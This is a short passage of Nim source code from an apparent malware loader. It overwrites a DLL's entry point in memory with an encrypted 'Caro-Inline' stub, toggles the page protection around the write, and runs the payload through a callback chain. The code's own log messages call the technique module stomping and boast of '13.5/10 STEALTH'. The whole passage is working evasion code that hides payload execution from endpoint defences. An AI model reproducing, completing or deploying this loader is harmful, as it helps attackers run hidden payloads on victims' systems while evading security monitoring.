          var oldProtect: DWORD
          if VirtualProtect(info.entryPoint, SIZE_T(stubSize),
                           PAGE_READWRITE, addr oldProtect) == 0:
            when defined(VERBOSE):
              echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
            return false

          copyMem(info.entryPoint, addr stubBytes[0], stubSize)

          when defined(VERBOSE):
            echo &"[+] Wrote {stubSize} bytes of Caro-Inline stub to {dllPath} entry point"

          # Restore protection
          var dummy: DWORD
          if VirtualProtect(info.entryPoint, SIZE_T(stubSize),
                           oldProtect, addr dummy) == 0:
            when defined(VERBOSE):
              echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
            return false

          when defined(VERBOSE):
            echo &"[+] Caro-Inline stub written to DLL entry: {cast[uint](info.entryPoint):X}"
            echo "[*] Starting callback chain → stub → decrypt → execute"

          # Execute via callback chain
          if not executeViaCallbackChain(info.entryPoint, stubSize):
            when defined(VERBOSE):
              echo "[!] Callback chain execution failed"
            return false

          when defined(VERBOSE):
            echo "[+] Module Stomping + Caro-Inline + Callback Chain complete (13.5/10 STEALTH!)"

          return true

